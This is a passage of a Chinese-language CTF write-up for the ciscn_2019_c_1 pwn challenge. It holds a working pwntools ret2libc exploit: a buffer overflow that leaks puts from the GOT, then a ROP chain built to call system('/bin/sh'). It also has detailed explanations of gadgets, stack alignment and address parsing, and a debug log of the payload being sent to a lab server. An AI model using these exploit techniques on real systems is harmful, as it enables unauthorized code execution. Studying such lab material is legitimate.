r.sendlineafter('Input your choice!\n','1')

#构建payload
payload = b'\0'+b'a'*(5*16+8-1)
payload=payload+p64(ret)
payload=payload+p64(pop_rdi)
payload=payload+p64(binsh)
payload=payload+p64(system)

#合适位置发送payload
r.sendlineafter('Input your Plaintext to be encrypted\n',payload)

#与靶机进行交互
r.interactive()
```

常规，得出flag

（注：这里有0和1供你选择，俩都试试，这里我试的0可以，1不行）

![](./images/107.webp)

![](./images/108.webp)

## 补充

### 1、ROP链payload构造

为什么 64 位 ROP 里要找 `pop rdi; ret`？

因为这题是 64 位程序，而 64 位 Linux 下函数传参方式和 32 位不同

在 32 位程序里，函数参数一般放在栈上，所以构造 `system("/bin/sh")` 时

payload 可以写成：

```
payload = padding + p32(system_addr) + p32(fake_ret) + p32(binsh_addr)
```

也就是：

```
system 地址
system 返回地址
"/bin/sh" 字符串地址
```

为什么32位需要返回地址，64位程序不用？

返回地址是函数调用时为了“函数执行完后知道回到哪里继续执行”而放在栈上的；

32 位程序中，函数参数通常也放在栈上，所以 ret2system 时要在栈上伪造出 `system` 调用时需要的结构，也就是 `system 地址 + system 返回地址 + 参数地址`。其中中间的返回地址只是给 `system` 执行完后返回用的占位。

64 位程序中，第一个参数通常不是从栈上取，而是从 `rdi` 寄存器里取，所以需要先用 `pop rdi; ret` 把 `/bin/sh` 的地址放进 `rdi`，再跳到 `system` 执行。程序代码本身一般不在栈上，而是在 `.text` 段；栈上主要存放局部变量、saved rbp/ebp、返回地址以及函数调用相关的数据
但严格来说，`system` 执行完以后还是会 `ret`，它也会需要返回地址。只是 CTF 里我们拿到 shell 后，一般不关心 `system` 返回以后程序去哪了。想更稳可以在后面接一个 `exit` 地址：

```
payload = padding
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
payload += p64(exit_addr)
```

好了，让我们回到64位程序ROP的payload讲解

其中第一个参数放在：

```
rdi
```

所以如果我们想执行：

```
system("/bin/sh");
```

就需要让程序满足：

```
rdi = "/bin/sh" 字符串地址
rip = system 函数地址
```

也就是说，不能像 32 位那样直接把 `/bin/sh` 地址放在 `system` 后面，因为 64 位的 `system` 不会从那里取第一个参数

我们需要先把 `/bin/sh` 的地址放进 `rdi`，然后再跳转到 `system`。

这时就要用到一个 gadget：

```
pop rdi ; ret
```

它的作用是：

```
pop rdi  → 从当前栈顶取出8字节数据，放进 `rdi` 寄存器，然后让 `rsp` 往后移动 8 字节

ret      → 从当前栈顶取出 8 字节数据，放进 `rip`，然后 CPU 跳到这个地址继续执行。
```

所以 `pop rdi; ret` 合起来是什么意思？

```
pop rdi
ret
```

合起来就是：

```
先从栈顶取 8 字节放进 rdi
再从新的栈顶取 8 字节放进 rip，让程序跳过去执行（以本题举例，跳到 `system` 以后，`system` 会按照 64 位调用约定，从 `rdi` 里取第一个参数）
```

所以 64 位 ROP 的 payload 通常是：

```
payload = padding
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

执行流程可以这样理解：

```
程序返回时执行 ret
→ 跳到 pop rdi ; ret

pop rdi
→ 把栈上的 binsh_addr 弹进 rdi

ret→ 跳到 system_addr

此时：
rdi = binsh_addr
rip = system_addr
```

详细一点，就是：

函数返回时，先执行原函数的 `ret`

`ret` 会从栈顶拿 8 字节放进 `rip`，然后让程序跳过去执行

```
rip = pop_rdi_ret
rsp 往后移动 8 字节
```

于是程序跳到：

```
pop rdi
ret
```

此时栈变成：

```
rsp →  /bin/sh 字符串地址
        system@plt 地址
```

然后执行：

```
pop rdi
```

`pop rdi` 会从当前栈顶拿 8 字节，放进 `rdi`：

```
rdi = /bin/sh 字符串地址
rsp 往后移动 8 字节
```

这时候栈变成：

```
rsp →  system@plt 地址
```

接着执行 gadget 里的：

```
ret
```

这个 `ret` 又会从当前栈顶拿 8 字节放进 `rip`：

```
rip = system@plt
```

于是程序跳到 `system@plt` 执行。

此时寄存器状态正好是：

```
rdi = /bin/sh 字符串地址
rip = system@plt
```

所以效果就是：

```
system("/bin/sh");
```

---

> 为什么要用 ROPgadget？

因为我们需要在程序里找到类似这样的指令片段：

```
pop rdi ; ret
```

这个片段不一定是程序员主动写出来的，而是二进制程序中已有指令组合出来的 gadget

所以我们可以用 `ROPgadget` 来查找：

```
ROPgadget --binary 文件地址 | grep "pop rdi"
```

找到后会得到类似：

```
0x0000000000400xxx : pop rdi ; ret
```

这个地址就可以放进 payload 里。

---

> 为什么 64 位里地址要用 `p64()`？

因为 64 位程序中地址是 8 字节。
函数返回时执行 `ret`，会从栈顶取 8 字节放进 `RIP`。

所以 64 位里要用：

```
p64(addr)
```

而不是：

```
p32(addr)
```

32 位是：

```
ret 取 4 字节 → 放进 EIP
```

64 位是：

```
ret 取 8 字节 → 放进 RIP
```

---

> system 地址用哪个？

如果程序里有 `system@plt`，也可以使用 `system@plt` 的地址。

`system@plt` 可以理解成程序中调用 libc `system` 函数的跳板，它是一段可执行代码，可以作为跳转目标。

但是在很多 64 位 ret2libc 题里，程序本身不一定直接有 `system@plt`，或者我们需要先泄露 libc 地址，再计算 libc 中真正的 `system` 地址。

这时一般流程是：

```
1. 泄露某个 libc 函数地址，比如 puts
2. 根据 libc 偏移算出 libc 基地址
3. 计算 system 地址
4. 计算 "/bin/sh" 字符串地址
5. 构造第二次 ROP，执行 system("/bin/sh")
```

也就是：

```
libc_base = leaked_puts - libc.symbols['puts']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))
```

然后 payload：

```
payload = padding
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

---

> 为什么不能用字符串里的 `"system"`？

因为字符串 `"system"` 只是普通数据，不是函数代码。

它在内存中可能只是：

```
73 79 73 74 65 6d 00s  y  s  t  e  m  \0
```

这只是字符串内容

如果把返回地址改成字符串 `"system"` 的地址，CPU 会跳到这几个字符那里，把它们当机器指令执行，大概率直接崩溃。

所以要分清：

```
system 函数地址 / system@plt 地址 → 代码地址，可以跳过去执行
"system" 字符串地址               → 数据地址，不能当函数执行
```

---

> 为什么 `/bin/sh` 字符串地址可以用？

因为 `/bin/sh` 不是拿来执行的，而是拿来当 `system` 的参数。

`system` 的函数原型可以理解成：

```
int system(const char *command);
```

它需要一个字符串地址作为参数。

所以 `/bin/sh` 的地址不是放在返回地址位置，而是要放进第一个参数寄存器 `rdi` 里。

因此 64 位 payload 里需要：

```
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

含义是：

```
pop rdi ; ret  → 把 /bin/sh 地址放进 rdi
/bin/sh 地址   → 作为 system 的第一个参数
system 地址    → 跳过去执行 system
```

---

> 为什么有时候还要加一个 ret？

64 位程序还可能遇到栈对齐问题。
有些情况下 payload 明明地址都对，但是跳到 `system` 后会崩，这时可能是栈没有按 16 字节对齐。

解决方法通常是在 `pop rdi; ret` 前面或者 `system` 前面加一个单独的 `ret` 地址：

```
payload = padding
payload += p64(ret_addr)
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

这个 `ret_addr` 的作用是让 `rsp` 多移动 8 字节，从而调整栈对齐。

---

所以ROP 可以总结成：

```
32 位：
padding + system地址 + system返回地址 + "/bin/sh"地址

64 位：
padding + pop rdi; ret + "/bin/sh"地址 + system地址
```

### 2、payload其他地方讲解

#### （1）为什么 payload 开头要放 \0？难道不是gets栈溢出吗，怎么先处理`strlen`了？

是，**溢出还是发生在 `gets` 那一步**，`strlen` 只是后面“处理已经溢出的内容”的函数

首先，`gets` 会把整个 payload 都读进 `buf`

然后到达strlen(buf)，`strlen` 从 `buf[0]` 开始数长度，读到\0就break了

#### （2）泄露地址的payload构建原理

本题第一阶段不是直接 getshell，而是先泄露 libc 地址。

因为我们还不知道 libc 的真实加载地址，所以需要先泄露一个 libc 函数的实际地址，比如 `puts`

第一阶段 payload 的核心是：

```
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(main)
```

它的目的相当于执行：

```
puts(puts_got);
```

也就是把 `puts` 函数在 GOT 表中保存的真实地址打印出来。

---

> 第一阶段 payload 解释

1. `payload += p64(pop_rdi)`

`pop_rdi` 是 `pop rdi; ret` 这个 gadget 的地址。

它的作用是：

```
从栈上取出下一个值，放进 rdi
```

因为 64 位程序第一个参数放在 `rdi` 里，所以调用 `puts` 前，需要先控制 `rdi`

---

2. `payload += p64(puts_got)`

`puts_got` 是 `puts` 函数在 GOT 表里的地址。

GOT 表里保存的是外部函数运行时的真实地址。

执行到 `pop rdi; ret` 时，这个值会被弹进 `rdi`：

```
rdi = puts_got
```

这样就相当于给 `puts` 设置好了参数。

---

3. `payload += p64(puts_plt)`

`puts_plt` 是程序里调用 `puts` 函数的跳板地址

它的作用大概是：

```
去 GOT 表里找 puts 的真实地址,然后跳过去执行
```

执行到这里时，相当于调用：

```
puts(puts_got);
```

因为此时：

```
rdi = puts_got
```

所以 `puts` 会把 `puts_got` 指向的内容打印出来，也就是 libc 中 `puts` 的真实地址。

泄露出 `puts` 地址后，就可以计算 libc 基地址。

---

4. `payload += p64(main)`

`main` 是程序主函数地址。

执行完 `puts` 后，程序会继续跳回 `main`，让我们可以再次输入第二个 payload。

这样就可以完成第二阶段攻击。

##### 总结

执行 `pop rdi`，将 `puts_got` 地址放入 `rdi` 寄存器。

执行 `puts_plt`，调用 `puts` 函数，`puts` 函数根据 `rdi` 寄存器中的地址，打印出 `puts` 函数的实际地址，实现地址泄露。

执行 `main`，程序返回到 `main` 函数，等待我们进行下一次输入和攻击。

#### （3）r.recvline()要写多少个

`r.recvline()` 的意思是：

```
从程序输出里一直读，直到遇到一个 \n 为止
```

所以它接收的是“一行”

这是在exp里输入context.log_level = ‘debug’返回的东西

```
➜  ~ python3 buuctf
[+] Opening connection to node5.buuoj.cn on port 28002: Done
[*] '/home/ljy/Desktop/Desktop/ciscn_2019_c_1'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[DEBUG] Received 0x3e bytes:
    b'EEEEEEE                            hh      iii                '
[DEBUG] Received 0x1d9 bytes:
    b'\n'
    b'EE      mm mm mmmm    aa aa   cccc hh          nn nnn    eee  \n'
    b'EEEEE   mmm  mm  mm  aa aaa cc     hhhhhh  iii nnn  nn ee   e \n'
    b'EE      mmm  mm  mm aa  aaa cc     hh   hh iii nn   nn eeeee  \n'
    b'EEEEEEE mmm  mm  mm  aaa aa  ccccc hh   hh iii nn   nn  eeeee \n'
    b'====================================================================\n'
    b'Welcome to this Encryption machine\n'
    b'\n'
    b'====================================================================\n'
    b'1.Encrypt\n'
    b'2.Decrypt\n'
    b'3.Exit\n'
    b'Input your choice!\n'
[DEBUG] Sent 0x2 bytes:
    b'1\n'
[DEBUG] Received 0x24 bytes:
    b'Input your Plaintext to be encrypted'
[DEBUG] Received 0x1 bytes:
    b'\n'
[DEBUG] Sent 0x79 bytes:
    00000000  00 61 61 61  61 61 61 61  61 61 61 61  61 61 61 61  │·aaa│aaaa│aaaa│aaaa│
    00000010  61 61 61 61  61 61 61 61  61 61 61 61  61 61 61 61  │aaaa│aaaa│aaaa│aaaa│
    *
    00000050  61 61 61 61  61 61 61 61  83 0c 40 00  00 00 00 00  │aaaa│aaaa│··@·│····│
    00000060  20 20 60 00  00 00 00 00  e0 06 40 00  00 00 00 00  │  `·│····│··@·│····│
    00000070  28 0b 40 00  00 00 00 00  0a                        │(·@·│····│·│
    00000079
[DEBUG] Received 0xa bytes:
    b'Ciphertext'
[DEBUG] Received 0x220 bytes:
    00000000  0a 0a c0 f9  a1 c9 9b 7f  0a 45 45 45  45 45 45 45  │····│····│·EEE│EEEE│
    00000010  20 20 20 20  20 20 20 20  20 20 20 20  20 20 20 20  │    │    │    │    │
    00000020  20 20 20 20  20 20 20 20  20 20 20 20  68 68 20 20  │    │    │    │hh  │
    00000030  20 20 20 20  69 69 69 20  20 20 20 20  20 20 20 20  │    │iii │    │    │
    00000040  20 20 20 20  20 20 20 0a  45 45 20 20  20 20 20 20  │    │   ·│EE  │    │
    00000050  6d 6d 20 6d  6d 20 6d 6d  6d 6d 20 20  20 20 61 61  │mm m│m mm│mm  │  aa│
    00000060  20 61 61 20  20 20 63 63  63 63 20 68  68 20 20 20  │ aa │  cc│cc h│h   │
    00000070  20 20 20 20  20 20 20 6e  6e 20 6e 6e  6e 20 20 20  │    │   n│n nn│n   │
    00000080  20 65 65 65  20 20 0a 45  45 45 45 45  20 20 20 6d  │ eee│  ·E│EEEE│   m│
    00000090  6d 6d 20 20  6d 6d 20 20  6d 6d 20 20  61 61 20 61  │mm  │mm  │mm  │aa a│
    000000a0  61 61 20 63  63 20 20 20  20 20 68 68  68 68 68 68  │aa c│c   │  hh│hhhh│
    000000b0  20 20 69 69  69 20 6e 6e  6e 20 20 6e  6e 20 65 65  │  ii│i nn│n  n│n ee│
    000000c0  20 20 20 65  20 0a 45 45  20 20 20 20  20 20 6d 6d  │   e│ ·EE│    │  mm│
    000000d0  6d 20 20 6d  6d 20 20 6d  6d 20 61 61  20 20 61 61  │m  m│m  m│m aa│  aa│
    000000e0  61 20 63 63  20 20 20 20  20 68 68 20  20 20 68 68  │a cc│    │ hh │  hh│
    000000f0  20 69 69 69  20 6e 6e 20  20 20 6e 6e  20 65 65 65  │ iii│ nn │  nn│ eee│
    00000100  65 65 20 20  0a 45 45 45  45 45 45 45  20 6d 6d 6d  │ee  │·EEE│EEEE│ mmm│
    00000110  20 20 6d 6d  20 20 6d 6d  20 20 61 61  61 20 61 61  │  mm│  mm│  aa│a aa│
    00000120  20 20 63 63  63 63 63 20  68 68 20 20  20 68 68 20  │  cc│ccc │hh  │ hh │
    00000130  69 69 69 20  6e 6e 20 20  20 6e 6e 20  20 65 65 65  │iii │nn  │ nn │ eee│
    00000140  65 65 20 0a  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  │ee ·│====│====│====│
    00000150  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  │====│====│====│====│
    *
    00000180  3d 3d 3d 3d  3d 3d 3d 3d  0a 57 65 6c  63 6f 6d 65  │====│====│·Wel│come│
    00000190  20 74 6f 20  74 68 69 73  20 45 6e 63  72 79 70 74  │ to │this│ Enc│rypt│
    000001a0  69 6f 6e 20  6d 61 63 68  69 6e 65 0a  0a 3d 3d 3d  │ion │mach│ine·│·===│
    000001b0  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  │====│====│====│====│
    *
    000001f0  3d 0a 31 2e  45 6e 63 72  79 70 74 0a  32 2e 44 65  │=·1.│Encr│ypt·│2.De│
    00000200  63 72 79 70  74 0a 33 2e  45 78 69 74  0a 49 6e 70  │cryp│t·3.│Exit│·Inp│
    00000210  75 74 20 79  6f 75 72 20  63 68 6f 69  63 65 21 0a  │ut y│our │choi│ce!·│
    00000220
```

debug 里显示的：

```
[DEBUG] Received 0xa bytes:
    b'Ciphertext'
[DEBUG] Received 0x220 bytes:
    00000000  0a 0a c0 f9 a1 c9 9b 7f 0a ...
```

这里的两个 `[DEBUG] Received` **不等于两次 `recvline()`**。

它只是底层 socket 分两次收到了数据：

```
第一次收到：b'Ciphertext'
第二次收到：b'\n\n\xc0\xf9\xa1\xc9\x9b\x7f\n...'
```

把它们拼起来，程序真实输出应该是：

```
Ciphertext\n
\n
泄露的 puts 地址\n
菜单 banner...
```

也就是：

```
b'Ciphertext\n'
b'\n'
b'\xc0\xf9\xa1\xc9\x9b\x7f\n'
b'EEEEEEE ...'
```

所以

```
第一个 recvline() 接收的是 b'Ciphertext\n'
第二个 recvline() 接收的是 b'\n'
第三个 recvline() 才是泄露出来的 puts 地址
```

> 那我怎么知道该看哪些[DEBUG]的Received？

很简单，因为我们exp是这样写的

```
r.sendlineafter('Input your Plaintext to be encrypted\n',payload)
```

因此，这两个Received其实是我们发送payload前程序所打印出来的东西，我们要接收的是泄露出来的 puts 地址，而且payload在这个时候还没发送，在这两个Received之后的sent才是我们的payload，因此，我们只需要看这两个Received之后的sent的下一个Received开始的代码即可，即上面所解释的

```
[DEBUG] Received 0x24 bytes:
    b'Input your Plaintext to be encrypted'
[DEBUG] Received 0x1 bytes:
    b'\n'
```

#### （4）接收puts地址的代码解释

这行代码：

```
puts_addr = u64(r.recvuntil(b'\n')[:-1].ljust(8, b'\x00'))
```

作用是：

```
接收泄露出来的 puts 地址
去掉最后的换行符
补齐成 8 字节
再转换成 64 位整数
```

前面我们已经用：

```
r.recvline()
r.recvline()
```

丢掉了两行无用输出：

```
b'Ciphertext\n'
b'\n'
```

所以接下来这一行：

```
r.recvuntil(b'\n')
```

接收到的就是泄露出来的 `puts` 地址，例如：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f\n'
```

注意这里最好写成：

```
b'\n'
```

而不是：

```
'\n'
```

因为在 Python3 里，pwntools 接收和发送的数据一般都是 `bytes` 类型。

---

`r.recvuntil(b'\n')` 的意思是：

```
一直接收数据，直到遇到换行符 \n 为止
```

比如它接收到：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f\n'
```

最后的 `\n` 是 `puts` 输出完内容后自动带上的换行符，不属于地址本身。

所以要用：

```
[:-1]
```

去掉最后一个字节，也就是去掉 `\n`。

处理后得到：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f'
```

---

然后是：

```
.ljust(8, b'\x00')
```

它的作用是：**把泄露出来的地址补齐到 8 字节**。

因为这是 64 位程序，地址长度是 8 字节，也就是：

```
64 bit = 8 byte
```

`u64()` 解析数据时也要求传进去的内容刚好是 8 字节。

但是实际泄露 libc 地址时，很多时候只会看到 6 个有效字节。

比如 libc 中 `puts` 的真实地址可能是：

```
0x00007f9bc9a1f9c0
```

这是一个完整的 64 位地址，按 8 字节写出来应该是：

```
00 00 7f 9b c9 a1 f9 c0
```

但是内存里保存地址时，不是这样从左到右存的。

在 x86 和 x86-64 架构里，地址一般是**小端序**存储。

所谓小端序，就是：

```
低位字节放在前面
高位字节放在后面
```

而我们正常这种比如0x123456的写法，是：

```
高位字节放在前面
低位字节放在后面
```

比如这个地址：

```
0x00007f9bc9a1f9c0
```

从高位到低位看是：

```
00 00 7f 9b c9 a1 f9 c0
```

但是在内存里按小端序存储时，会反过来：

```
c0 f9 a1 c9 9b 7f 00 00
```

所以 `puts` 泄露出来时，可能表现成：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f'
```

你会发现这里只泄露出了 6 字节：

```
c0 f9 a1 c9 9b 7f
```

后面的两个字节：

```
00 00
```

没有显示出来。

为什么没有显示出来？

因为这两个字节是：

```
b'\x00\x00'
```

也就是空字节。

像 `puts` 这种输出字符串的函数，遇到 `\x00` 会认为字符串结束，所以后面的 `\x00\x00` 不会被打印出来。

但是它们其实是完整 64 位地址的一部分。

所以我们要手动补回去：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f'
```

补齐成：（无论大小端序，一般我们补0都是往高位字节补）

```
b'\xc0\xf9\xa1\xc9\x9b\x7f\x00\x00'
```

这样才是完整的 8 字节地址。

这就是：

```
.ljust(8, b'\x00')
```

的作用。

PS：

向左边补就是：

```
.rjust(8, b'\x00')
```

`ljust` 的意思是：

```
left justify让原来的内容靠左
```

内容靠左之后，不够的地方就在**右边补**

而 `rjust` 的意思是：

```
right justify让原来的内容靠右
```

内容靠右之后，不够的地方就在**左边补**

---

简单理解大小端序：

假设有一个 4 字节数据：

```
0x12345678
```

按正常从左到右看：

```
12 34 56 78
```

其中：

```
12 是高位字节
78 是低位字节
```

大端序存储是：

```
12 34 56 78
```

也就是高位在前。

小端序存储是：

```
78 56 34 12
```

也就是低位在前。

x86 / x86-64 使用的是小端序，所以地址：

```
0x00007f9bc9a1f9c0
```

在内存中是：

```
c0 f9 a1 c9 9b 7f 00 00
```

因此泄露出来的前 6 字节：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f'
```

需要在右边补：

```
b'\x00\x00'
```

变成：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f\x00\x00'
```

然后才能交给：

```
u64()
```

解析成正确的 64 位地址

这个判断我们在最开始checksec的时候就可以看到，不用自己瞎猜：

```
Arch: amd64-64-little
```

可以拆成三部分理解：

```
amd64   → 64 位 x86 架构
64      → 64 位程序
little  → 小端序
```

所以它告诉你：

```
这是一个 64 位小端序程序
```

PS：

在 pwn 里处理地址时，核心只看两件事：

```
1. 我现在拿到的是整数地址，还是原始字节/字符串？
2. 我要拿它去计算，还是写进 payload？
```

最重要的一句话：

```
原始字节 / 字符串    →  先转成整数地址
整数地址            →  可以直接计算
整数地址写进 payload  →  用 p64 / p32 打包
```

也就是：

```
泄露数据 bytes  →  u64/u32  →  整数地址  →  p64/p32  →  payload 字节
```

---

> 什么时候可以直接用？

如果拿到的是这种：

```
addr = 0x7f9bc9a1f9c0
```

这种已经是 Python 里的**整数地址**了，可以直接用于计算，不需要自己管大小端序。

比如：

```
0x7f9bc9a1f9c0
```

是人能看的数字形式，不是内存里的字节顺序，所以不用手动反过来。

但是注意，**如果要把这个地址写进 payload，还是要用 `p64()` 或 `p32()` 打包**，不能直接拼整数。

比如 64 位程序里：

```
payload += p64(addr)
```

也就是说：

```
整数地址用于计算时：直接用整数地址
写进 payload 时：p64(addr) / p32(addr)
```

---

> 什么时候要考虑大小端序？

只有在这两种情况下需要考虑大小端序：

```
1. 原始字节 → 整数地址
2. 整数地址 → payload 字节
```

也就是用这些函数的时候：

```
u64()
u32()
p64()
p32()
```

比如程序泄露出来的是：

```
data = b'\xc0\xf9\xa1\xc9\x9b\x7f'
```

这是**原始字节**，不是整数地址。

因为程序是：

```
amd64-64-little
```

说明它是 64 位小端序程序。

小端序的意思是：

```
低位字节在前
高位字节在后
```

所以：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f'
```

要按小端序解析，不能直接当成：

```
0xc0f9a1c99b7f
```

正确做法是：

```
addr = u64(data.ljust(8, b'\x00'))
```

得到的才是：

```
0x7f9bc9a1f9c0
```

所以：

```
看到 b'\x..' 这种原始字节 → 用 u64/u32 转成整数地址
看到 0x... 这种整数地址   → 用于计算时可以直接用
```

如果这个原始字节是从 `recvline()` 接收到的，最后一般会带一个换行符 `\n`，就要先去掉换行符：

```
data = r.recvline()
addr = u64(data[:-1].ljust(8, b'\x00'))
```

---

> debug 里的 `00 22 33 44` 怎么看？

如果你在 debug 里看到：

```
00 22 33 44
```

这不是普通数字，它是 pwntools 把**原始字节**显示成十六进制给你看。

它等价于：

```
b'\x00\x22\x33\x44'
```

所以本质上，它和：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f'
```

是一类东西，都是**原始字节**。

区别只是显示方式不同：

```
debug 里显示：00 22 33 44
Python 里写法：b'\x00\x22\x33\x44'
```

如果程序是小端序，那么这 4 个字节解析成整数时：

```
内存中的原始字节：00 22 33 44
小端序含义：第一个字节 00 是最低位，最后一个字节 44 是最高位
整数形式：0x44332200
```

如果你真的想手动测试，可以写：

```
data = bytes.fromhex("00 22 33 44")
addr = u64(data.ljust(8, b'\x00'))
```

但是平时写 exp 时，一般不需要手动 `bytes.fromhex()`。

因为脚本里通常是直接：

```
data = r.recvline()
addr = u64(data[:-1].ljust(8, b'\x00'))
```

---

> 字符串形式的地址怎么处理？

如果拿到的是：

```
data = b'0x7f9bc9a1f9c0'
```

注意它虽然长得像地址，但它是字符串形式的地址。

它里面的内容是字符：

```
0 x 7 f 9 b ...
```

换成十六进制 ASCII 字节大概是：

```
30 78 37 66 39 62 ...
```

它不是原始地址字节：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f'
```

所以不能用：

```
u64(data)
```

`u64()` 是用来解析**内存原始字节**的。

而：

```
b'0x7f9bc9a1f9c0'
```

是一个**数字的文本表示**，所以要用 `int()` 把文本转成整数。

```
data = b'0x7f9bc9a1f9c0'
addr = int(data, 16)
```

这里的 `16` 表示：

```
按十六进制来理解这个字符串
```

因为里面是：

```
0x7f9b...
```

这是十六进制。

如果没有 `0x`，比如：

```
data = b'7f9bc9a1f9c0'
```

这也是十六进制字符串：

```
addr = int(data, 16)
```

如果是十进制字符串，比如：

```
data = b'140307123456000'
```

就用：

```
addr = int(data)
```

---

为什么有时候 `int()` 后面写 `16`，有时候不写？

因为 `int()` 默认按十进制解析。

比如：

```
int(b'1234')
```

等价于：

```
int(b'1234', 10)
```

结果就是十进制的：

```
1234
```

但是如果你写：

```
int(b'7f9bc9a1f9c0')
```

会报错，因为默认十进制里没有 `f` 这种字符。

所以十六进制字符串要写：

```
int(data, 16)
```

也就是：

```
十进制字符串 → int(data)
十六进制字符串 → int(data, 16)
```

---

最终只记这个表就行：（这里涉及到大小端序的就以小端序举例）

```
看到 0x7f9bc9a1f9c0：
    这是整数地址
    用于计算时可以直接用
    写进 payload 时用 p64(addr) / p32(addr)

看到 b'\xc0\xf9\xa1\xc9\x9b\x7f'：
    这是原始字节
    用 u64(data.ljust(8, b'\x00')) 转成整数地址
    如果是 32 位程序，就用 u32(data.ljust(4, b'\x00'))

看到 debug 里的 00 22 33 44：
    这是原始字节的显示形式
    等价于 b'\x00\x22\x33\x44'
    本质上和 b'\x..' 这种是一样的
    正常 exp 里一般不用手动转
    真要手动测试才用 bytes.fromhex("00 22 33 44")

看到 b'0x7f9bc9a1f9c0'：
    这是十六进制字符串
    用 int(data, 16)

看到 b'7f9bc9a1f9c0'：
    这也是十六进制字符串
    用 int(data, 16)

看到 b'140307123456000'：
    这是十进制字符串
    用 int(data)
```

第一次泄露时：
内存字节 → 整数地址
用 u64()

中间计算时：
整数地址 → 整数地址
直接加减

第二次写 payload 时：
整数地址 → 内存字节
用 p64()

---

最后是：

```
u64(...)
```

`u64()` 是 pwntools 里的函数，作用是把 8 字节的小端序数据转换成 64 位整数。

例如：

```
u64(b'\xc0\xf9\xa1\xc9\x9b\x7f\x00\x00')
```

会得到类似：

```
0x7f9bc9a1f9c0
```

这个值就是泄露出来的 `puts` 函数真实地址。

---

所以这行代码完整拆开就是：

```
data = r.recvuntil(b'\n')      # 接收一行泄露数据
data = data[:-1]               # 去掉最后的换行符
data = data.ljust(8, b'\x00')  # 补齐到 8 字节
puts_addr = u64(data)          # 转换成 64 位地址
```

简写在一起就是：

```
puts_addr = u64(r.recvuntil(b'\n')[:-1].ljust(8, b'\x00'))
```

`recvuntil()` 的意思是：

```
一直接收，直到遇到指定内容为止
```

所以要告诉它“收到什么为止”，比如：

```
r.recvuntil(b'\n')
```

表示：

```
一直接收，直到遇到换行符 \n
```

而：

```
r.recvline()
```

本身就是“接收一行”，默认读到 `\n` 为止，所以不用额外写 `b'\n'`

即也可以写成：

```
puts_addr = u64(r.recvline()[:-1].ljust(8, b'\x00'))
```

因为这里本质上就是接收一行数据。

---

需要注意，不建议用：

```
strip()
```

比如：

```
u64(r.recvline().strip().ljust(8, b'\x00'))
```

虽然很多时候也能跑通，但 `strip()` 默认会去掉字符串或 bytes 两边的**空白字符**，比如：

```
\x0a\x20\x09
```

如果泄露地址里刚好包含这些字节，可能会把地址的一部分误删掉。

所以更推荐用：

```
[:-1]
```

只去掉最后的换行符

对 `bytes` 来说，默认会去掉这些：

```
b' \t\n\r\x0b\f'
```

分别是：

```
b' '     空格，0x20
b'\t'    制表符，0x09
b'\n'    换行符，0x0a
b'\r'    回车符，0x0d
b'\x0b'  垂直制表符
b'\f'    换页符，0x0c
```

> 我怎么判断是字符串还是bytes呢，strip错了怎么办？

在 pwn 里，基本上你从程序接收到的东西都是 bytes

在 Python3 里可以这样判断：

```
type(data)
```

如果输出是：

```
<class 'bytes'>
```

说明它是 bytes。

如果输出是：

```
<class 'str'>
```

说明它是字符串。

也可以直接看写法：

```
b'abc'   # bytes
'abc'    # str
```

也就是：

```
前面有 b 的，是 bytes
前面没有 b 的，是 str
```

比如：

```
data = r.recvline()
print(type(data))
print(repr(data))
```

一般会看到：

```
<class 'bytes'>
b'\xc0\xf9\xa1\xc9\x9b\x7f\n'
```

这里的：

```
b'\xc0\xf9\xa1\xc9\x9b\x7f\n'
```

就是 bytes，不是普通字符串

> 那我怎么加在脚本上？

在写

```
puts_addr = u64(r.recvline().strip().ljust(8, b'\x00'))
```

前

可以用这几行调试一下

```
data = r.recvline()      # 从程序输出中接收一行数据，直到遇到换行符 \n 为止，并把这一行保存到 data 里

print(type(data))        # 打印 data 的类型，用来看它是 bytes 还是 str

print(repr(data))        # 打印 data 的原始形式，可以看到 \n、\x00、\x7f 这类不可见字节，方便我们进一步调试，比如对比一下里面的东西有没有被误删
```

如果是bytes的话，可以在后面补下列代码，或者把这几行调试的直接替换成上面说的完整代码，strip()和[:-1]都行

```
puts_addr = u64(data.strip().ljust(8, b'\x00'))
```

就OK了

#### （5）libc的计算

程序里的函数的地址跟它所使用的libc里的函数地址不一样

函数运行时真实地址 = libc 基地址 + 函数在 libc 里的偏移

```
libc = LibcSearcher('puts', puts_addr)
```

这个 `libc` **不是 libc 基地址，也不是程序里加载的那个 libc 本体**。

它更像是一个“查询对象”：

```
根据你泄露出来的 puts_addr
去 LibcSearcher 的 libc 数据库里找可能匹配的 libc 版本。
```

找到以后，这个对象就知道这个 libc 版本里：

```
puts 的偏移是多少
system 的偏移是多少
"/bin/sh" 字符串的偏移是多少
```

所以后面才能：

```
libc.dump('puts')
libc.dump('system')
libc.dump('str_bin_sh')
```

---

> 为什么通过 `puts` 可以 dump 出 `system` 和 `/bin/sh`？

因为它们都在同一个 libc 文件里。

程序运行时大概是这样：

```
程序本体
    ↓
链接同一个 libc.so.6
    ↓
libc 里有 puts、system、read、printf、"/bin/sh" 等东西
```

